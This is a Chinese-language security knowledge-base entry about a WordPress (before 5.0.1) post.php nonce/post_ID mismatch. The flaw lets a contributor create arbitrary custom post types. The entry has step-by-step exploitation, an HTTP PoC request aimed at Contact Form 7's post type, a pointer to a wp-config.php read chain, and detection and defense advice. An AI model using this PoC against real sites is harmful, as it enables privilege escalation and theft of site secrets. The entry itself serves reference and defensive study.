---
id: web-generic-auth-wordpress-post-php-get-post-vs-post-id-post-type-nonce-bypass
title: WordPress post.php 的 GET post 与 POST post_ID 不一致：contributor 用自己帖子换 add-post nonce 后 wp_insert_post 创建任意 post_type
type: scenario
domain: web
path: web/generic/auth
technique: wordpress-post-php-post-type-nonce-post-id-mismatch
tags:
- php
- wordpress
- authorization
- nonce
- post-type
- privilege-escalation
- capability
cve: []
severity: high
confidence: high
status: verified
affected_versions: WordPress < 5.0.1（原文时间线：2018/12/13 在 5.0.1 版发布修复补丁）
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1383
  verified_at: '2026-12-19T11:37:55+08:00'
  notes: 已对照原文 0x04-0x05 核对：GET post 取 post_type 过 add-<type> nonce、仅 isset($_POST['post_ID']) 才 unset post_type 并 wp_update_post、否则 wp_insert_post 的逻辑与原文一致；affected_versions WordPress < 5.0.1 依原文时间线 2018/12/13 5.0.1 发布修复补丁；dedup 判 new 核实无同链；无比赛名/URL/文章ID泄漏。
url: /docs/web/generic/auth/web-generic-auth-wordpress-post-php-get-post-vs-post-id-post-type-nonce-bypass/
draft: false
kb_aliases:
- WordPress 任意 post_type 创建
- post.php nonce 绕过
- add-post nonce
- wp_insert_post post_type 越权
- WordPress 自定义文章类型权限提升
---

## 一句话结论

低权限用户（contributor/投稿者）向 `wp-admin/post.php` 提交时同时带上 `$_GET['post']=自己可访问的普通 post ID`、`$_POST['post_type']=目标自定义文章类型` 和 `add-post` nonce：nonce 校验按 GET post 得到的 `post` 类型取名并通过，而"更新还是新建/是否删除 post_type"只检查 `$_POST['post_ID']`；不带 `post_ID` 就进入 `wp_insert_post($post_details)` 并以 `$_POST['post_type']` 落库，从而创建通常只有管理员才能使用的任意自定义文章类型，滥用插件注册的该类型功能。

## 原理

- `/wp-admin/post.php` 解析文章 ID：`if (isset($_GET['post'])) $post_id = $_GET['post']; elseif (isset($_POST['post_ID'])) $post_id = $_POST['post_ID'];`
- 确定文章类型：`$post_type = $post_id ? get_post_type($post_id) : $_POST['post_type'];`
- nonce 名由该 `$post_type` 拼出：`$nonce_name = "add-" . $post_type; wp_verify_nonce($_POST['nonce'], $nonce_name)`。普通 `post` 所有人可创建，故 `add-post` nonce 任何登录用户都能从"写文章"页拿到；`add-example_post_type` 只有能打开该类型编辑页的管理员才有。
- 原意是：带文章 ID 时走 `wp_update_post()`，并在 `isset($_POST['post_ID'])` 时 `unset($post_details['post_type'])` 防止改类型。缺陷在于 `$_GET['post']` 同样能设置 `$post_id`，但第 3 步的 unset 与分支判断只看 `$_POST['post_ID']`。
- 攻击组合：`$_GET['post']=<自己可编辑的普通 post>` → `$post_type='post'` → `add-post` nonce 通过；不传 `$_POST['post_ID']` → 走 `wp_insert_post($post_details)` 分支，`post_type` 仍是 `$_POST['post_type']` 的攻击者值 → 新建出任意 post_type 的文章。
- 插件用 `register_post_type()` 注册自定义类型时若未显式设 `capability_type`/`capabilities`（默认沿用 `post` 能力集），"只有管理员能用"只是靠编辑页面开头 `current_user_is_administrator()` 自查；通过本漏洞创建出该类型文章/进入其功能即可绕过整个功能边界。

## 触发条件

- WordPress 核心受影响版本（原文：5.0.1 修复）。
- 攻击者至少拥有 contributor 权限（可创建普通 post，从而拿到 `add-post` nonce）。
- 站点启用注册自定义 post_type 的插件（如 Contact Form 7、Jetpack 等），且该类型靠管理员专属页面而非 capability 限制访问。
- 该 post_type 存在可被滥用的功能/数据（表单配置、文件附件、meta 字段等）。

## 利用步骤

1. 以 contributor 登录，打开"写文章"页或自己某篇普通 post 的编辑页，取得 `add-post` nonce。
2. 发送 `POST /wp-admin/post.php?post=<自己的普通 post ID>`，body 带 `post_type=<目标自定义类型>`、`post_title`、`post_content`、`nonce=<add-post nonce>`。不要带 `post_ID`。
3. WordPress 用 GET 的 post ID 得 `post` 类型并通过 nonce；因未设 `$_POST['post_ID']` 进入 `wp_insert_post`，以 `$_POST['post_type']` 创建新文章。
4. 新文章属于目标自定义类型，进入其管理员专属能力；结合插件功能继续利用（如 Contact Form 7 本地文件附件读 `wp-config.php`）。

## PoC

```http
POST /wp-admin/post.php?post=<contributor自有的普通postID> HTTP/1.1
Host: <wordpress>
Cookie: wordpress_logged_in_...=<contributor 会话>

post_type=wpcf7_contact_form&post_title=poc&post_content=poc&nonce=<add-post nonce>
```

（nonce 取普通 post 的 `add-post`；不得出现 `post_ID` 字段）

## 变体与关联

- 用 `$_POST['post_ID']` 传 ID 会进入 `wp_update_post` 并 unset `post_type`，无法改型；必须用 `$_GET['post']`。
- XMLRPC / REST API 创建文章不做该 nonce 检查，但无法直接设置文章 meta，单独不足以触发依赖 meta 的插件漏洞（原文）。
- 后续 sink：[[web-generic-auth-contact-form-7-local-file-attachment-wp-config-mail-read]]（Contact Form 7 5.0.3 本地文件附件读 wp-config.php）。
- 同属 WordPress 权限校验缺陷：[[web-generic-auth-wordpress-idx-broker-wrapper-page-missing-capability]]、[[web-generic-auth-wordpress-cve-2019-17671-static-query-var-private-page-view]]。

## 检测与防御

- 检测：`wp-admin/post.php` 请求带 `post` 查询参数但不带 `post_ID`，且 `post_type` 与 `get_post_type($_GET['post'])` 不一致；contributor/subscriber 创建了非 `post`/`page` 类型文章；自定义 post_type 文章的作者异常。
- 防御：升级 WordPress ≥ 5.0.1；插件调用 `register_post_type()` 时显式设置 `capability_type`/`capabilities`（如 `capability_type => 'page'` 仅编辑/管理员可建）；对自定义类型做 `map_meta_cap`；限制低权限角色数量。
